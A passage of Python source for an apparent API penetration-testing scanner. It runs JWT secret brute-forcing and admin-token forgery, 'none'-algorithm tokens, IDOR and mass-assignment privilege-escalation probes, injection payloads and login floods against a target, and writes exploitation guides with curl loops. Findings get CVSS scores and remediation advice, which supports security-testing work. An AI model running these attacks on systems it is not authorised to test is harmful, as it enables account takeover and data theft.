                    malicious_token = jwt.encode(malicious_payload, secret, algorithm=header.get('alg', 'HS256'))
                    
                    # Test the malicious token
                    headers = {'Authorization': f'Bearer {malicious_token}'}
                    response = self.make_request('GET', '/users/v1', headers=headers)
                    
                    if response and response.status_code == 200:
                        self.add_vulnerability({
                            "id": "AUTH_001",
                            "title": "JWT Secret Brute Force",
                            "severity": "Critical",
                            "description": f"JWT secret successfully brute forced: '{secret}'",
                            "endpoint": "/users/v1",
                            "method": "GET",
                            "payload": f"Secret: {secret}",
                            "evidence": f"Successfully created admin token and accessed protected endpoint",
                            "impact": "Complete authentication bypass and privilege escalation",
                            "remediation": "Use strong, randomly generated JWT secrets and implement proper key rotation"
                        })
                        break
                        
                except jwt.InvalidTokenError:
                    continue
                    
        except Exception as e:
            self.logger.error(f"JWT brute force test failed: {e}")

    def test_jwt_algorithm_confusion(self):
        """Test JWT algorithm confusion attack"""
        self.logger.info("Testing JWT algorithm confusion...")
        
        valid_token = self.get_valid_jwt_token()
        if not valid_token:
            return
            
        try:
            # Get the payload without verification
            payload = jwt.decode(valid_token, options={"verify_signature": False})
            
            # Create token with 'none' algorithm
            none_token = jwt.encode(payload, '', algorithm='none')
            
            # Test with none algorithm
            headers = {'Authorization': f'Bearer {none_token}'}
            response = self.make_request('GET', '/users/v1', headers=headers)
            
            if response and response.status_code == 200:
                self.add_vulnerability({
                    "id": "AUTH_002", 
                    "title": "JWT Algorithm Confusion",
                    "severity": "High",
                    "description": "JWT 'none' algorithm accepted",
                    "endpoint": "/users/v1",
                    "method": "GET",
                    "payload": "Algorithm: none",
                    "evidence": "Successfully accessed protected endpoint with 'none' algorithm token",
                    "impact": "Authentication bypass",
                    "remediation": "Explicitly whitelist allowed JWT algorithms and reject 'none' algorithm"
                })
                
        except Exception as e:
            self.logger.error(f"JWT algorithm confusion test failed: {e}")

    def test_authentication_bypass(self):
        """Test various authentication bypass techniques"""
        self.logger.info("Testing authentication bypass...")
        
        auth_endpoints = [ep for ep in self.endpoints if ep.get('authentication_required', True)]
        
        for endpoint in auth_endpoints:
            path = endpoint['path']
            methods = endpoint['methods']
            
            for method in methods:
                # Test 1: No authorization header
                response = self.make_request(method, path)
                if response and response.status_code == 200:
                    self.add_vulnerability({
                        "id": "AUTH_003",
                        "title": "Authentication Bypass - Missing Auth Header",
                        "severity": "High",
                        "description": "Protected endpoint accessible without authentication",
                        "endpoint": path,
                        "method": method,
                        "evidence": f"Endpoint returned {response.status_code} without authentication",
                        "impact": "Unauthorized access to protected resources",
                        "remediation": "Implement proper authentication checks on all protected endpoints"
                    })
                
                # Test 2: Invalid/malformed tokens
                malformed_tokens = [
                    "Bearer invalid_token",
                    "Bearer ",
                    "invalid_token",
                    "Bearer aaaaa.bbbbb.ccccc"
                ]
                
                for token in malformed_tokens:
                    headers = {'Authorization': token}
                    response = self.make_request(method, path, headers=headers)
                    if response and response.status_code == 200:
                        self.add_vulnerability({
                            "id": "AUTH_003",
                            "title": "Authentication Bypass - Invalid Token",
                            "severity": "High", 
                            "description": "Protected endpoint accessible with invalid token",
                            "endpoint": path,
                            "method": method,
                            "payload": token,
                            "evidence": f"Endpoint returned {response.status_code} with invalid token",
                            "impact": "Authentication bypass",
                            "remediation": "Properly validate JWT tokens and reject invalid tokens"
                        })

    def test_authorization_controls(self):
        """Test authorization and access control vulnerabilities"""
        self.logger.info("Testing authorization controls...")
        
        # Test BOLA/IDOR
        self.test_broken_object_level_authorization()
        
        # Test function level authorization
        self.test_broken_function_level_authorization()
        
        # Test privilege escalation
        self.test_privilege_escalation()

    def test_broken_object_level_authorization(self):
        """Test for Broken Object Level Authorization (BOLA/IDOR)"""
        self.logger.info("Testing for BOLA/IDOR vulnerabilities...")
        
        # Create test users first
        user1_token = self.create_test_user("testuser1", "password123", "test1@example.com")
        user2_token = self.create_test_user("testuser2", "password456", "test2@example.com")
        
        if not user1_token or not user2_token:
            self.logger.warning("Could not create test users for BOLA testing")
            return
        
        # Test accessing other user's data
        user_endpoints = [ep for ep in self.endpoints if '{user_id}' in ep['path']]
        
        for endpoint in user_endpoints:
            path = endpoint['path']
            methods = endpoint['methods']
            
            # Try to access user2's data with user1's token
            for method in methods:
                test_path = path.replace('{user_id}', '2')  # Assuming user2 has ID 2
                headers = {'Authorization': f'Bearer {user1_token}'}
                
                response = self.make_request(method, test_path, headers=headers)
                
                if response and response.status_code == 200:
                    self.add_vulnerability({
                        "id": "AUTHZ_001",
                        "title": "Broken Object Level Authorization (BOLA/IDOR)",
                        "severity": "High",
                        "description": "User can access other user's data",
                        "endpoint": test_path,
                        "method": method,
                        "evidence": f"User1 successfully accessed User2's data at {test_path}",
                        "impact": "Unauthorized access to other users' sensitive data",
                        "remediation": "Implement proper object-level authorization checks"
                    })

    def test_broken_function_level_authorization(self):
        """Test for broken function level authorization"""
        self.logger.info("Testing function level authorization...")
        
        # Get regular user token
        user_token = self.create_test_user("regularuser", "password123", "regular@example.com")
        if not user_token:
            return
        
        # Test admin functions with regular user token
        admin_endpoints = [
            "/users/v1",  # List all users (admin function)
            "/users/v1/1",  # Delete user (admin function)
        ]
        
        for endpoint_path in admin_endpoints:
            for method in ['GET', 'DELETE', 'PUT', 'POST']:
                headers = {'Authorization': f'Bearer {user_token}'}
                response = self.make_request(method, endpoint_path, headers=headers)
                
                if response and response.status_code == 200:
                    self.add_vulnerability({
                        "id": "AUTHZ_002",
                        "title": "Broken Function Level Authorization",
                        "severity": "High",
                        "description": "Regular user can access admin functions",
                        "endpoint": endpoint_path,
                        "method": method,
                        "evidence": f"Regular user successfully accessed admin function {method} {endpoint_path}",
                        "impact": "Privilege escalation to admin level",
                        "remediation": "Implement proper role-based access control"
                    })

    def test_privilege_escalation(self):
        """Test for privilege escalation vulnerabilities"""
        self.logger.info("Testing privilege escalation...")
        
        # Test mass assignment in user registration/update
        registration_data = {
            "username": "eviluser",
            "password": "password123",
            "email": "evil@example.com",
            "role": "admin",  # Try to set admin role
            "is_admin": True,
            "permissions": ["admin", "read", "write", "delete"]
        }
        
        response = self.make_request('POST', '/users/v1/register', 
                                   json=registration_data,
                                   headers={'Content-Type': 'application/json'})
        
        if response and response.status_code in [200, 201]:
            # Try to login with the potentially escalated user
            login_response = self.make_request('POST', '/users/v1/login',
                                             json={"username": "eviluser", "password": "password123"},
                                             headers={'Content-Type': 'application/json'})
            
            if login_response and login_response.status_code == 200:
                try:
                    login_data = login_response.json()
                    token = login_data.get('auth_token') or login_data.get('token')
                    
                    if token:
                        # Test admin functions
                        headers = {'Authorization': f'Bearer {token}'}
                        admin_test = self.make_request('GET', '/users/v1', headers=headers)
                        
                        if admin_test and admin_test.status_code == 200:
                            self.add_vulnerability({
                                "id": "AUTHZ_003",
                                "title": "Privilege Escalation via Mass Assignment",
                                "severity": "Critical",
                                "description": "User can escalate privileges during registration",
                                "endpoint": "/users/v1/register",
                                "method": "POST",
                                "payload": json.dumps(registration_data),
                                "evidence": "Successfully registered user with admin privileges",
                                "impact": "Complete privilege escalation to admin level",
                                "remediation": "Implement input validation and whitelist allowed fields"
                            })
                except:
                    pass

    def test_input_validation(self):
        """Test input validation vulnerabilities"""
        self.logger.info("Testing input validation...")
        
        # Test SQL injection
        self.test_sql_injection()
        
        # Test NoSQL injection  
        self.test_nosql_injection()
        
        # Test XSS
        self.test_xss_vulnerabilities()

    def test_nosql_injection(self):
        """Test for NoSQL injection vulnerabilities"""
        self.logger.info("Testing NoSQL injection...")
        
        for endpoint in self.endpoints:
            path = endpoint['path']
            methods = endpoint['methods']
            params = endpoint.get('parameters', {})
            
            for method in methods:
                # Test body parameters with NoSQL payloads
                for param in params.get('body_params', []):
                    for payload in self.nosql_payloads:
                        test_body = {param: payload}
                        response = self.make_request(method, path, json=test_body,
                                                   headers={'Content-Type': 'application/json'})
                        
                        if self.detect_nosql_injection_response(response):
                            self.add_vulnerability({
                                "id": "INJECT_002",
                                "title": "NoSQL Injection",
                                "severity": "High",
                                "description": f"NoSQL injection found in parameter '{param}'",
                                "endpoint": path,
                                "method": method,
                                "payload": json.dumps(payload),
                                "parameter": param,
                                "evidence": "NoSQL injection indicators detected",
                                "impact": "Database bypass, data extraction",
                                "remediation": "Implement proper input validation for NoSQL queries"
                            })

    def test_xss_vulnerabilities(self):
        """Test for XSS vulnerabilities"""
        self.logger.info("Testing XSS vulnerabilities...")
        
        for endpoint in self.endpoints:
            path = endpoint['path']
            methods = endpoint['methods']
            params = endpoint.get('parameters', {})
            
            for method in methods:
                # Test body parameters
                for param in params.get('body_params', []):
                    for payload in self.xss_payloads:
                        test_body = {param: payload}
                        response = self.make_request(method, path, json=test_body,
                                                   headers={'Content-Type': 'application/json'})
                        
                        if response and payload in response.text:
                            self.add_vulnerability({
                                "id": "XSS_001",
                                "title": "Cross-Site Scripting (XSS)",
                                "severity": "Medium",
                                "description": f"XSS vulnerability found in parameter '{param}'",
                                "endpoint": path,
                                "method": method,
                                "payload": payload,
                                "parameter": param,
                                "evidence": "XSS payload reflected in response",
                                "impact": "Client-side code execution",
                                "remediation": "Implement proper output encoding and input validation"
                            })

    def test_business_logic(self):
        """Test business logic vulnerabilities"""
        self.logger.info("Testing business logic...")
        
        # Test user registration with existing username
        self.test_duplicate_registration()
        
        # Test negative values in numeric fields
        self.test_negative_values()

    def test_duplicate_registration(self):
        """Test duplicate user registration"""
        username = "duplicatetest"
        
        # Register user first time
        reg_data = {
            "username": username,
            "password": "password123", 
            "email": "duplicate@example.com"
        }
        
        response1 = self.make_request('POST', '/users/v1/register', json=reg_data,
                                    headers={'Content-Type': 'application/json'})
        
        # Try to register same user again
        response2 = self.make_request('POST', '/users/v1/register', json=reg_data,
                                    headers={'Content-Type': 'application/json'})
        
        if response2 and response2.status_code in [200, 201]:
            self.add_vulnerability({
                "id": "LOGIC_001",
                "title": "Duplicate User Registration",
                "severity": "Medium",
                "description": "Application allows duplicate user registration",
                "endpoint": "/users/v1/register",
                "method": "POST",
                "evidence": "Successfully registered duplicate username",
                "impact": "Account enumeration, data integrity issues",
                "remediation": "Implement proper uniqueness validation"
            })

    def test_negative_values(self):
        """Test handling of negative values"""
        # Test with numeric parameters
        for endpoint in self.endpoints:
            params = endpoint.get('parameters', {})
            path = endpoint['path']
            
            for param in params.get('query_params', []):
                if param in ['limit', 'offset', 'page', 'size']:
                    test_params = {param: -1}
                    response = self.make_request('GET', path, params=test_params)
                    
                    if response and response.status_code == 200:
                        try:
                            data = response.json()
                            if isinstance(data, list) and len(data) > 100:  # Suspicious large response
                                self.add_vulnerability({
                                    "id": "LOGIC_002",
                                    "title": "Negative Value Handling",
                                    "severity": "Low",
                                    "description": f"Negative value in '{param}' returns large dataset",
                                    "endpoint": path,
                                    "method": "GET",
                                    "payload": f"{param}=-1",
                                    "evidence": f"Large response with {len(data)} items",
                                    "impact": "Potential data exposure",
                                    "remediation": "Validate numeric inputs for positive values"
                                })
                        except:
                            pass

    def test_rate_limiting(self):
        """Test rate limiting vulnerabilities"""
        self.logger.info("Testing rate limiting...")
        
        # Test login endpoint for brute force protection
        login_endpoint = "/users/v1/login"
        
        # Make rapid requests
        start_time = time.time()
        success_count = 0
        
        for i in range(20):  # Try 20 rapid requests
            login_data = {
                "username": "nonexistent",
                "password": f"wrongpass{i}"
            }
            
            response = self.make_request('POST', login_endpoint, json=login_data,
                                       headers={'Content-Type': 'application/json'})
            
            if response and response.status_code != 429:  # Not rate limited
                success_count += 1
            
            time.sleep(0.1)  # Small delay
        
        end_time = time.time()
        
        if success_count > 15:  # Too many successful requests
            self.add_vulnerability({
                "id": "RATE_001",
                "title": "Lack of Rate Limiting",
                "severity": "Medium",
                "description": "No rate limiting on authentication endpoint",
                "endpoint": login_endpoint,
                "method": "POST",
                "evidence": f"{success_count}/20 requests successful in {end_time - start_time:.2f} seconds",
                "impact": "Brute force attacks possible",
                "remediation": "Implement rate limiting and account lockout mechanisms"
            })

    def test_data_exposure(self):
        """Test for excessive data exposure"""
        self.logger.info("Testing data exposure...")
        
        # Create a test user and check what data is returned
        token = self.create_test_user("datatest", "password123", "datatest@example.com")
        if not token:
            return
        
        headers = {'Authorization': f'Bearer {token}'}
        
        # Test user listing endpoint
        response = self.make_request('GET', '/users/v1', headers=headers)
        
        if response and response.status_code == 200:
            try:
                data = response.json()
                if isinstance(data, list) and data:
                    user_obj = data[0]
                    sensitive_fields = ['password', 'password_hash', 'secret', 'token', 'key']
                    
                    exposed_fields = []
                    for field in sensitive_fields:
                        if field in user_obj:
                            exposed_fields.append(field)
                    
                    if exposed_fields:
                        self.add_vulnerability({
                            "id": "DATA_001",
                            "title": "Excessive Data Exposure",
                            "severity": "High",
                            "description": "Sensitive user data exposed in API response",
                            "endpoint": "/users/v1",
                            "method": "GET",
                            "evidence": f"Exposed fields: {', '.join(exposed_fields)}",
                            "impact": "Sensitive data leakage",
                            "remediation": "Filter sensitive fields from API responses"
                        })
            except:
                pass

    # Helper methods
    
    def get_valid_jwt_token(self) -> Optional[str]:
        """Get a valid JWT token for testing"""
        # Try to create a test user and get token
        return self.create_test_user("jwttest", "password123", "jwttest@example.com")

    def create_test_user(self, username: str, password: str, email: str) -> Optional[str]:
        """Create a test user and return auth token"""
        try:
            # Register user
            reg_data = {
                "username": username,
                "password": password,
                "email": email
            }
            
            response = self.make_request('POST', '/users/v1/register', json=reg_data,
                                       headers={'Content-Type': 'application/json'})
            
            if not response or response.status_code not in [200, 201]:
                return None
            
            # Login to get token
            login_data = {
                "username": username,
                "password": password
            }
            
            login_response = self.make_request('POST', '/users/v1/login', json=login_data,
                                             headers={'Content-Type': 'application/json'})
            
            if login_response and login_response.status_code == 200:
                login_result = login_response.json()
                return login_result.get('auth_token') or login_result.get('token')
                
        except Exception as e:
            self.logger.debug(f"Test user creation failed: {e}")
            
        return None

    def register_test_users(self):
        """Register multiple test users for testing"""
        test_users_data = [
            {"username": "admin_test", "password": "admin123", "email": "admin@test.com"},
            {"username": "user_test", "password": "user123", "email": "user@test.com"},
            {"username": "victim_test", "password": "victim123", "email": "victim@test.com"}
        ]
        
        for user_data in test_users_data:
            token = self.create_test_user(user_data["username"], user_data["password"], user_data["email"])
            if token:
                self.test_users[user_data["username"]] = {
                    "token": token,
                    "credentials": user_data
                }

    def make_request(self, method: str, path: str, **kwargs) -> Optional[requests.Response]:
        """Make HTTP request with error handling and rate limiting"""
        try:
            url = urljoin(self.target_url, path)
            time.sleep(self.request_delay)  # Rate limiting
            
            response = self.session.request(method, url, **kwargs)
            self.security_results["test_summary"]["total_tests"] += 1
            
            return response
            
        except Exception as e:
            self.logger.debug(f"Request failed: {method} {path} - {e}")
            return None

    def detect_nosql_injection_response(self, response: Optional[requests.Response]) -> bool:
        """Detect NoSQL injection based on response"""
        if not response:
            return False
        
        # Check for NoSQL error messages
        nosql_errors = [
            "mongoerror", "bad query", "javascript execution failed",
            "invalid bson", "syntax error in module"
        ]
        
        response_text = response.text.lower()
        for error in nosql_errors:
            if error in response_text:
                return True
        
        # Check for unexpected large responses
        try:
            data = response.json()
            if isinstance(data, list) and len(data) > 1000:
                return True
        except:
            pass
        
        return False

    def add_vulnerability(self, vuln_data: Dict[str, Any]):
        """Add vulnerability to results with CVSS scoring"""
        vuln_data["test_timestamp"] = datetime.now().isoformat()
        vuln_data["vulnerability_id"] = f"VULN_{len(self.security_results['vulnerabilities']) + 1:03d}"
        
        # Calculate CVSS v3.1 score
        cvss_data = self.calculate_cvss_score(vuln_data)
        vuln_data.update(cvss_data)
        
        # Add technical proof of concept
        vuln_data["proof_of_concept"] = self.generate_proof_of_concept(vuln_data)
        
        # Add business impact assessment
        vuln_data["business_impact"] = self.assess_business_impact(vuln_data)
        
        self.security_results["vulnerabilities"].append(vuln_data)
        self.security_results["test_summary"]["vulnerabilities_found"] += 1
        
        # Count by severity
        severity = vuln_data.get("severity", "Low").lower()
        if severity == "critical":
            self.security_results["test_summary"]["critical_vulnerabilities"] += 1
        elif severity == "high":
            self.security_results["test_summary"]["high_vulnerabilities"] += 1
        elif severity == "medium":
            self.security_results["test_summary"]["medium_vulnerabilities"] += 1
        else:
            self.security_results["test_summary"]["low_vulnerabilities"] += 1
        
        self.logger.warning(f"Vulnerability found: {vuln_data['title']} at {vuln_data['endpoint']}")

    def calculate_cvss_score(self, vuln_data: Dict[str, Any]) -> Dict[str, Any]:
        """Calculate CVSS v3.1 score based on vulnerability characteristics"""
        vuln_id = vuln_data.get('id', 'UNKNOWN')
        endpoint = vuln_data.get('endpoint', '')
        method = vuln_data.get('method', 'GET')
        
        # CVSS v3.1 Base Metrics
        cvss_metrics = {
            "attack_vector": "Network",  # AV:N
            "attack_complexity": "Low",  # AC:L
            "privileges_required": "None",  # PR:N
            "user_interaction": "None",  # UI:N
            "scope": "Unchanged",  # S:U
            "confidentiality_impact": "None",  # C:N
            "integrity_impact": "None",  # I:N
            "availability_impact": "None"  # A:N
        }
        
        # Vulnerability-specific CVSS scoring
        if vuln_id == "AUTH_001":  # JWT Secret Brute Force
            cvss_metrics.update({
                "attack_complexity": "Low",
                "privileges_required": "None",
                "confidentiality_impact": "High",
                "integrity_impact": "High",
                "availability_impact": "High",
                "scope": "Changed"
            })
            base_score = 10.0
            severity = "Critical"
            
        elif vuln_id == "AUTH_002":  # JWT Algorithm Confusion
            cvss_metrics.update({
                "attack_complexity": "Low",
                "privileges_required": "None",
                "confidentiality_impact": "High",
                "integrity_impact": "High",
                "availability_impact": "None"
            })
            base_score = 9.1
            severity = "Critical"
            
        elif vuln_id == "AUTH_003":  # Authentication Bypass
            cvss_metrics.update({
                "attack_complexity": "Low",
                "privileges_required": "None",
                "confidentiality_impact": "High",
                "integrity_impact": "Low",
                "availability_impact": "None"
            })
            base_score = 8.2
            severity = "High"
            
        elif vuln_id == "AUTHZ_001":  # BOLA/IDOR
            cvss_metrics.update({
                "attack_complexity": "Low",
                "privileges_required": "Low",
                "confidentiality_impact": "High",
                "integrity_impact": "Low",
                "availability_impact": "None"
            })
            base_score = 7.1
            severity = "High"
            
        elif vuln_id == "AUTHZ_002":  # Broken Function Level Authorization
            cvss_metrics.update({
                "attack_complexity": "Low",
                "privileges_required": "Low",
                "confidentiality_impact": "High",
                "integrity_impact": "High",
                "availability_impact": "High",
                "scope": "Changed"
            })
            base_score = 9.9
            severity = "Critical"
            
        elif vuln_id == "AUTHZ_003":  # Privilege Escalation
            cvss_metrics.update({
                "attack_complexity": "Low",
                "privileges_required": "None",
                "confidentiality_impact": "High",
                "integrity_impact": "High",
                "availability_impact": "High",
                "scope": "Changed"
            })
            base_score = 10.0
            severity = "Critical"
            
        elif vuln_id == "INJECT_001":  # SQL Injection
            cvss_metrics.update({
                "attack_complexity": "Low",
                "privileges_required": "None",
                "confidentiality_impact": "High",
                "integrity_impact": "High",
                "availability_impact": "High"
            })
            base_score = 9.8
            severity = "Critical"
            
        elif vuln_id == "INJECT_002":  # NoSQL Injection
            cvss_metrics.update({
                "attack_complexity": "Low",
                "privileges_required": "None",
                "confidentiality_impact": "High",
                "integrity_impact": "Low",
                "availability_impact": "None"
            })
            base_score = 8.2
            severity = "High"
            
        elif vuln_id == "DATA_001":  # Excessive Data Exposure
            cvss_metrics.update({
                "attack_complexity": "Low",
                "privileges_required": "Low",
                "confidentiality_impact": "High",
                "integrity_impact": "None",
                "availability_impact": "None"
            })
            base_score = 6.5
            severity = "Medium"
            
        elif vuln_id == "RATE_001":  # Lack of Rate Limiting
            cvss_metrics.update({
                "attack_complexity": "Low",
                "privileges_required": "None",
                "confidentiality_impact": "None",
                "integrity_impact": "Low",
                "availability_impact": "Low"
            })
            base_score = 5.3
            severity = "Medium"
            
        else:  # Default scoring
            base_score = 4.0
            severity = "Low"
        
        # Generate CVSS vector string
        cvss_vector = self.generate_cvss_vector(cvss_metrics)
        
        return {
            "cvss_version": "3.1",
            "cvss_score": base_score,
            "cvss_severity": severity,
            "cvss_vector": cvss_vector,
            "cvss_metrics": cvss_metrics,
            "exploitability_score": round(base_score * 0.6, 1),
            "impact_score": round(base_score * 0.4, 1)
        }

    def generate_cvss_vector(self, metrics: Dict[str, str]) -> str:
        """Generate CVSS v3.1 vector string"""
        vector_mapping = {
            "attack_vector": {"Network": "N", "Adjacent": "A", "Local": "L", "Physical": "P"},
            "attack_complexity": {"Low": "L", "High": "H"},
            "privileges_required": {"None": "N", "Low": "L", "High": "H"},
            "user_interaction": {"None": "N", "Required": "R"},
            "scope": {"Unchanged": "U", "Changed": "C"},
            "confidentiality_impact": {"None": "N", "Low": "L", "High": "H"},
            "integrity_impact": {"None": "N", "Low": "L", "High": "H"},
            "availability_impact": {"None": "N", "Low": "L", "High": "H"}
        }
        
        vector_parts = ["CVSS:3.1"]
        vector_parts.append(f"AV:{vector_mapping['attack_vector'][metrics['attack_vector']]}")
        vector_parts.append(f"AC:{vector_mapping['attack_complexity'][metrics['attack_complexity']]}")
        vector_parts.append(f"PR:{vector_mapping['privileges_required'][metrics['privileges_required']]}")
        vector_parts.append(f"UI:{vector_mapping['user_interaction'][metrics['user_interaction']]}")
        vector_parts.append(f"S:{vector_mapping['scope'][metrics['scope']]}")
        vector_parts.append(f"C:{vector_mapping['confidentiality_impact'][metrics['confidentiality_impact']]}")
        vector_parts.append(f"I:{vector_mapping['integrity_impact'][metrics['integrity_impact']]}")
        vector_parts.append(f"A:{vector_mapping['availability_impact'][metrics['availability_impact']]}")
        
        return "/".join(vector_parts)

    def generate_proof_of_concept(self, vuln_data: Dict[str, Any]) -> Dict[str, Any]:
        """Generate detailed proof of concept for vulnerability"""
        vuln_id = vuln_data.get('id', 'UNKNOWN')
        endpoint = vuln_data.get('endpoint', '')
        method = vuln_data.get('method', 'GET')
        
        poc = {
            "description": "Step-by-step exploitation guide",
            "prerequisites": [],
            "steps": [],
            "expected_result": "",
            "tools_required": [],
            "curl_example": "",
            "risk_factors": []
        }
        
        if vuln_id == "AUTH_001":  # JWT Secret Brute Force
            poc.update({
                "description": "Demonstrates how to brute force JWT secret and forge admin tokens",
                "prerequisites": ["Valid user account", "JWT token sample"],
                "steps": [
                    "1. Register a regular user account",
                    "2. Obtain a valid JWT token through login",
                    "3. Extract JWT header and payload (without signature verification)",
                    "4. Attempt common secrets: ['secret', 'key', 'password', '123456']",
                    "5. For each secret, try to decode the JWT",
                    "6. Create malicious payload with admin privileges",
                    "7. Sign new token with discovered secret",
                    "8. Use forged token to access admin endpoints"
                ],
                "expected_result": "Successful access to admin functions with forged token",
                "tools_required": ["curl", "jwt-decode library", "wordlist"],
                "curl_example": f"curl -X {method} {endpoint} -H 'Authorization: Bearer <forged_admin_token>'",
                "risk_factors": ["Complete authentication bypass", "Privilege escalation", "Data breach potential"]
            })
            
        elif vuln_id == "AUTH_002":  # JWT Algorithm Confusion
            poc.update({
                "description": "Exploit JWT algorithm confusion to bypass signature verification",
                "prerequisites": ["Valid JWT token"],
                "steps": [
                    "1. Obtain a valid JWT token",
                    "2. Decode the token to extract header and payload",
                    "3. Modify the algorithm in header to 'none'",
                    "4. Remove the signature part",
                    "5. Encode the modified token",
                    "6. Send request with 'none' algorithm token"
                ],
                "expected_result": "Access granted without proper signature verification",
                "tools_required": ["jwt-decode library", "base64 encoding"],
                "curl_example": f"curl -X {method} {endpoint} -H 'Authorization: Bearer <none_algorithm_token>'",
                "risk_factors": ["Authentication bypass", "Signature verification failure"]
            })
            
        elif vuln_id == "AUTHZ_001":  # BOLA/IDOR
            poc.update({
                "description": "Access other users' data through insecure direct object references",
                "prerequisites": ["Two user accounts"],
                "steps": [
                    "1. Create User A and User B accounts",
                    "2. Login as User A and note the user ID",
                    "3. Access User A's data normally",
                    "4. Change the user ID in the request to User B's ID",
                    "5. Observe if User B's data is returned"
                ],
                "expected_result": "Unauthorized access to other user's sensitive data",
                "tools_required": ["Two user accounts", "HTTP client"],
                "curl_example": f"curl -X {method} {endpoint.replace('{user_id}', '2')} -H 'Authorization: Bearer <user1_token>'",
                "risk_factors": ["Data breach", "Privacy violation", "Unauthorized access"]
            })
            
        elif vuln_id == "RATE_001":  # Lack of Rate Limiting
            poc.update({
                "description": "Demonstrate lack of rate limiting on authentication endpoint",
                "prerequisites": ["Target endpoint", "Multiple requests capability"],
                "steps": [
                    "1. Identify authentication endpoint",
                    "2. Prepare multiple login attempts with different passwords",
                    "3. Send rapid consecutive requests (20+ requests)",
                    "4. Monitor response codes and timing",
                    "5. Verify no rate limiting or account lockout occurs"
                ],
                "expected_result": "All requests processed without rate limiting",
                "tools_required": ["HTTP client", "Scripting capability"],
                "curl_example": f"for i in {{1..20}}; do curl -X {method} {endpoint} -d '{{\"username\":\"admin\",\"password\":\"pass$i\"}}'; done",
                "risk_factors": ["Brute force attacks", "Account enumeration", "DoS potential"]
            })
            
        # Add more POCs for other vulnerability types...
        
        return poc

    def assess_business_impact(self, vuln_data: Dict[str, Any]) -> Dict[str, Any]:
        """Assess business impact of vulnerability"""
        vuln_id = vuln_data.get('id', 'UNKNOWN')
        cvss_score = vuln_data.get('cvss_score', 0)
        
        impact = {
            "financial_impact": "Unknown",
            "operational_impact": "Unknown",
            "reputational_impact": "Unknown",
            "regulatory_impact": "Unknown",
            "data_at_risk": [],
            "affected_users": "Unknown",
            "business_processes": []
        }
        
        if cvss_score >= 9.0:  # Critical
            impact.update({
                "financial_impact": "Severe - Potential for significant financial losses",
                "operational_impact": "Critical - Complete system compromise possible",
                "reputational_impact": "Severe - Major brand damage likely",
                "regulatory_impact": "High - Likely regulatory violations",
                "affected_users": "All users",
                "business_processes": ["Authentication", "Authorization", "Data Access"]
            })
        elif cvss_score >= 7.0:  # High
            impact.update({
                "financial_impact": "High - Moderate to significant financial impact",
                "operational_impact": "High - Major business functions affected",
                "reputational_impact": "High - Significant brand damage possible",
                "regulatory_impact": "Medium - Potential regulatory issues",
                "affected_users": "Multiple users",
                "business_processes": ["User Management", "Data Security"]
            })
        elif cvss_score >= 4.0:  # Medium
            impact.update({
                "financial_impact": "Medium - Limited financial impact",
                "operational_impact": "Medium - Some business functions affected",
                "reputational_impact": "Medium - Minor brand damage possible",
                "regulatory_impact": "Low - Minimal regulatory concerns",
                "affected_users": "Limited users",
                "business_processes": ["Specific Features"]
            })
        else:  # Low
            impact.update({
                "financial_impact": "Low - Minimal financial impact",
                "operational_impact": "Low - Minor operational issues",
                "reputational_impact": "Low - Negligible brand impact",
                "regulatory_impact": "None - No regulatory implications",
                "affected_users": "Few users",
                "business_processes": ["Minor Features"]
            })
        
        # Vulnerability-specific business impact
        if vuln_id in ["AUTH_001", "AUTH_002", "AUTHZ_003"]:
            impact["data_at_risk"] = ["User credentials", "Personal data", "Administrative data", "System configuration"]
        elif vuln_id in ["AUTHZ_001", "AUTHZ_002"]:
            impact["data_at_risk"] = ["User personal data", "Account information", "Private content"]
        elif vuln_id in ["INJECT_001", "INJECT_002"]:
            impact["data_at_risk"] = ["Database contents", "User data", "Application secrets", "System information"]
        elif vuln_id == "DATA_001":
            impact["data_at_risk"] = ["User personal information", "Account details", "Sensitive attributes"]
        elif vuln_id == "RATE_001":
            impact["data_at_risk"] = ["Account availability", "Service availability"]
        
        return impact

    def calculate_test_statistics(self):
        """Calculate vulnerability statistics and generate executive summary"""
        vulns = len(self.security_results["vulnerabilities"])
        
        # Count vulnerabilities by severity
        severity_counts = {"Critical": 0, "High": 0, "Medium": 0, "Low": 0}
        for vuln in self.security_results["vulnerabilities"]:
            severity = vuln.get("severity", "Medium")
            if severity in severity_counts:
                severity_counts[severity] += 1
        
        self.security_results["test_summary"]["vulnerabilities_found"] = vulns
        self.security_results["test_summary"]["critical_vulnerabilities"] = severity_counts["Critical"]
        self.security_results["test_summary"]["high_vulnerabilities"] = severity_counts["High"] 
        self.security_results["test_summary"]["medium_vulnerabilities"] = severity_counts["Medium"]
        self.security_results["test_summary"]["low_vulnerabilities"] = severity_counts["Low"]
        self.security_results["test_summary"]["endpoints_tested"] = len(self.endpoints)
        self.security_results["test_summary"]["security_score"] = max(0, 100 - (vulns * 10))  # Scoring based on vulnerabilities
        
        # Generate executive summary
        self.generate_executive_summary()
        
        # Generate remediation roadmap
        self.generate_remediation_roadmap()

    def generate_executive_summary(self):
        """Generate executive summary for management audience"""
        summary = self.security_results["test_summary"]
        critical_count = summary["critical_vulnerabilities"]
        high_count = summary["high_vulnerabilities"]
        medium_count = summary["medium_vulnerabilities"]
        total_vulns = summary["vulnerabilities_found"]
        
        # Overall risk rating
        if critical_count > 0:
            risk_rating = "Critical"
            business_impact = "Severe - Immediate business risk requiring urgent attention"
            compliance_status = "Non-Compliant - Critical security gaps identified"
            recommendation_priority = "Immediate Action Required"
            estimated_fix_time = "1-2 weeks for critical issues"
        elif high_count > 0:
            risk_rating = "High"
            business_impact = "High - Significant security risks that could impact business operations"
            compliance_status = "At Risk - Important security controls missing"
            recommendation_priority = "High Priority - Address within 30 days"
            estimated_fix_time = "2-4 weeks for high priority issues"
        elif medium_count > 0:
            risk_rating = "Medium"
            business_impact = "Medium - Moderate security risks that should be addressed"
            compliance_status = "Partially Compliant - Some security improvements needed"
            recommendation_priority = "Medium Priority - Address within 90 days"
            estimated_fix_time = "4-8 weeks for medium priority issues"
        elif total_vulns > 0:
            risk_rating = "Low"
            business_impact = "Low - Minor security improvements recommended"
            compliance_status = "Largely Compliant - Minor gaps identified"
            recommendation_priority = "Low Priority - Address within 6 months"
            estimated_fix_time = "2-3 months for low priority issues"
        else:
            risk_rating = "Acceptable"
            business_impact = "Minimal - No significant security risks identified"
            compliance_status = "Compliant - Security controls appear adequate"
            recommendation_priority = "Maintain Current Security Posture"
            estimated_fix_time = "No immediate fixes required"
        
        self.security_results["executive_summary"] = {
            "overall_risk_rating": risk_rating,
            "total_vulnerabilities": total_vulns,
            "critical_issues": critical_count,
